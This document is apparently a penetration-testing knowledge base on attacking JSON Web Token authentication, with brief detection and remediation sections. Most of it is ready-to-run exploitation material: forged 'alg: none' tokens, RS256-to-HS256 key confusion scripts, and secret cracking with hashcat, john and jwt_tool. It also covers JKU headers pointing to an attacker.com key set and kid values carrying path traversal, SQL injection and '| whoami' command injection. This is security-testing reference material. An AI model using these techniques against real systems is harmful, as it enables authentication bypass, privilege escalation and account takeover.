# JWT (JSON Web Token) Attack Knowledge Base

## Overview

JWT (JSON Web Token) is a widely used standard (RFC 7519) for authentication and authorization in modern web applications and APIs. JWT attacks exploit weaknesses in token generation, validation, or implementation to forge tokens, escalate privileges, or bypass authentication entirely.

- **OWASP Classification**: A07:2021 - Identification and Authentication Failures
- **Common Targets**: REST APIs, single-page applications, microservice authentication, OAuth/OIDC implementations
- **Severity**: High to Critical (CVSS 7.5-9.8)
- **Impact**: Authentication bypass, privilege escalation, account takeover, unauthorized API access

## Detection Methods

### Identifying JWT Usage

1. **Look for JWT tokens** in Authorization headers, cookies, URL parameters
2. **JWT format**: Three base64url-encoded segments separated by dots: `header.payload.signature`
3. **Starts with** `eyJ` (base64url encoding of `{"`)

### Manual Testing

```bash
# Decode JWT (does NOT verify signature)
echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiYWRtaW4iOmZhbHNlLCJpYXQiOjE1MTYyMzkwMjJ9.abc" | cut -d. -f2 | base64 -d 2>/dev/null

# Decode header
echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9" | base64 -d 2>/dev/null

# Online: jwt.io for interactive decoding

# Python quick decode
python3 -c "import jwt; print(jwt.decode('TOKEN_HERE', options={'verify_signature': False}))"
```

### Automated Detection

```bash
# jwt_tool - comprehensive JWT testing
python3 jwt_tool.py TOKEN_HERE

# jwt_tool - scan all known vulnerabilities
python3 jwt_tool.py TOKEN_HERE -M at

# jwt_tool - tamper claims
python3 jwt_tool.py TOKEN_HERE -T

# Nuclei JWT templates
nuclei -u "http://target.com" -t jwt/ -silent
```

### Judgment Criteria

- Application accepts modified JWT tokens
- `alg: none` tokens are accepted
- Application uses symmetric signing with weak/guessable keys
- JWK/JKU headers are processed without validation
- Expired tokens are still accepted
- Signature is not validated

## Exploitation Techniques

### Algorithm "none" Attack

```bash
# The "none" algorithm means no signature verification
# Original header: {"alg":"HS256","typ":"JWT"}
# Modified header: {"alg":"none","typ":"JWT"}

# jwt_tool
python3 jwt_tool.py TOKEN_HERE -X a

# Manual construction
# 1. Decode and modify header
echo -n '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=' | tr '+/' '-_'
# 2. Decode and modify payload
echo -n '{"sub":"admin","role":"admin","iat":1516239022}' | base64 | tr -d '=' | tr '+/' '-_'
# 3. Combine: header.payload. (empty signature)
# Result: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiIsImlhdCI6MTUxNjIzOTAyMn0.

# Try variations
{"alg":"None"}
{"alg":"NONE"}
{"alg":"nOnE"}
```

### Algorithm Confusion (RS256 to HS256)

```bash
# If the server uses RS256 (asymmetric), switch to HS256 (symmetric)
# and sign with the public key (which is known/obtainable)

# Step 1: Obtain the public key
# From /.well-known/jwks.json, /oauth/jwks, certificate endpoint, or TLS certificate

# Step 2: Convert public key to proper format
openssl x509 -pubkey -noout -in cert.pem > public.pem

# Step 3: Use jwt_tool
python3 jwt_tool.py TOKEN_HERE -X k -pk public.pem

# Step 4: Manual with Python
python3 -c "
import jwt
public_key = open('public.pem').read()
token = jwt.encode({'sub':'admin','role':'admin'}, public_key, algorithm='HS256')
print(token)
"
```

### JWT Secret Brute Force

```bash
# jwt_tool brute force
python3 jwt_tool.py TOKEN_HERE -C -d /usr/share/wordlists/rockyou.txt

# hashcat - JWT cracking (mode 16500)
hashcat -a 0 -m 16500 TOKEN_HERE /usr/share/wordlists/rockyou.txt

# john the ripper
echo "TOKEN_HERE" > jwt.txt
john jwt.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256

# c-jwt-cracker (fast, brute force short secrets)
./jwtcrack TOKEN_HERE

# Common weak secrets to try
secret
password
123456
key
jwt_secret
changeme
your-256-bit-secret  (jwt.io default)
```

### JWK Header Injection

```bash
# Inject attacker's public key into the JWT header
# The server trusts the key embedded in the token

# jwt_tool
python3 jwt_tool.py TOKEN_HERE -X i

# Manual steps:
# 1. Generate RSA key pair
openssl genrsa -out attacker.pem 2048
openssl rsa -in attacker.pem -pubout -out attacker_pub.pem

# 2. Convert public key to JWK format
# 3. Add JWK to JWT header:
# {"alg":"RS256","typ":"JWT","jwk":{"kty":"RSA","n":"...","e":"AQAB"}}
# 4. Modify payload claims
# 5. Sign with attacker's private key
```

### JKU/X5U Header Injection

```bash
# JKU (JWK Set URL) - Point to attacker-controlled JWKS
# x5u (X.509 URL) - Point to attacker-controlled certificate

# Step 1: Generate key pair
openssl genrsa -out attacker.pem 2048

# Step 2: Create JWKS file and host on attacker server
# jwks.json: {"keys":[{"kty":"RSA","n":"...","e":"AQAB","kid":"attacker-key"}]}

# Step 3: Modify JWT header
# {"alg":"RS256","typ":"JWT","jku":"https://attacker.com/.well-known/jwks.json","kid":"attacker-key"}

# Step 4: Sign with attacker private key
python3 jwt_tool.py TOKEN_HERE -X s -ju "https://attacker.com/jwks.json"
```

### KID (Key ID) Injection

```bash
# kid parameter can be vulnerable to injection

# Directory traversal - use a known file as the key
# {"alg":"HS256","kid":"../../dev/null"}
# Sign with empty string (content of /dev/null)
python3 jwt_tool.py TOKEN_HERE -I -hc kid -hv "../../dev/null" -S hs256 -p ""

# kid with public file
# {"alg":"HS256","kid":"../../var/www/html/robots.txt"}
# Sign with the content of robots.txt

# kid SQL injection
# {"alg":"HS256","kid":"' UNION SELECT 'secret-key' -- "}
# Sign with 'secret-key'

# kid command injection (rare)
# {"alg":"HS256","kid":"| whoami"}
```

### Claim Manipulation

```bash
# jwt_tool - tamper mode
python3 jwt_tool.py TOKEN_HERE -T

# Common claims to modify:
# sub (subject) - change user ID
# role / roles - escalate privileges
# admin - set to true
# iss (issuer) - change issuer
# exp (expiration) - extend token lifetime
# iat (issued at) - backdate token
# aud (audience) - change intended audience
# scope - add additional permissions

# Example: escalate to admin
# Original: {"sub":"user123","role":"user","admin":false}
# Modified: {"sub":"user123","role":"admin","admin":true}

# If signature is not checked, this works directly
# Otherwise, combine with algorithm attacks
```

### Cross-Service JWT Reuse

```bash
# Try using JWT from one service on another service
# Microservices may share the same signing key

# Get token from Service A
TOKEN=$(curl -s http://service-a.target.com/login -d '...' | jq -r .token)

# Try on Service B
curl http://service-b.target.com/api/admin -H "Authorization: Bearer $TOKEN"
```

### Expired Token Exploitation

```bash
# Try using expired tokens
# Some servers do not validate exp claim

# Check token expiry
python3 -c "
import jwt, datetime
decoded = jwt.decode('TOKEN_HERE', options={'verify_signature': False})
exp = datetime.datetime.fromtimestamp(decoded.get('exp', 0))
print(f'Expires: {exp}')
print(f'Expired: {exp < datetime.datetime.now()}')
"

# If expired tokens are accepted, modify exp to far future
# exp: 99999999999 (Nov 2286)
```

### JWT Tool Full Scan

```bash
# Run all attacks automatically
python3 jwt_tool.py TOKEN_HERE -M at -t "http://target.com/api/protected" -rh "Authorization: Bearer"

# Flags:
# -M at: All tests mode
# -t: Target URL to test each forged token against
# -rh: Request header format
# -rc: Response code to consider success (default 200)
# -pd: POST data to include
```

## Verification Methods

1. **Confirm bypass**: Successfully access protected resources with forged/modified token
2. **Test privilege escalation**: Verify admin claims grant admin access
3. **Check all endpoints**: Test modified token against multiple endpoints
4. **Evidence collection**:
   - Original token (decoded header and payload)
   - Modified token (decoded header and payload)
   - HTTP requests with forged tokens
   - HTTP responses confirming access
   - Tool output showing successful attacks

## Remediation Suggestions

### Quick Mitigations
- Reject `alg: none` tokens explicitly
- Enforce a single expected algorithm on the server side
- Use strong, random secrets for HMAC (minimum 256 bits)
- Validate `exp`, `nbf`, and `iss` claims
- Implement token revocation for logout

### Root Cause Fixes
- Use asymmetric algorithms (RS256, ES256) instead of HMAC when possible
- Never trust the `alg` header from the token; enforce expected algorithm server-side
- Validate `jku`, `jwk`, `x5u`, `kid` headers against allowlists
- Store secrets securely (environment variables, secrets manager, not in source code)
- Keep JWT libraries updated to latest versions
- Use short token expiry times (15-30 minutes) with refresh token rotation
- Implement server-side session tracking alongside JWT
- Sanitize `kid` parameter to prevent injection attacks
- Consider using opaque tokens with server-side session store for sensitive applications
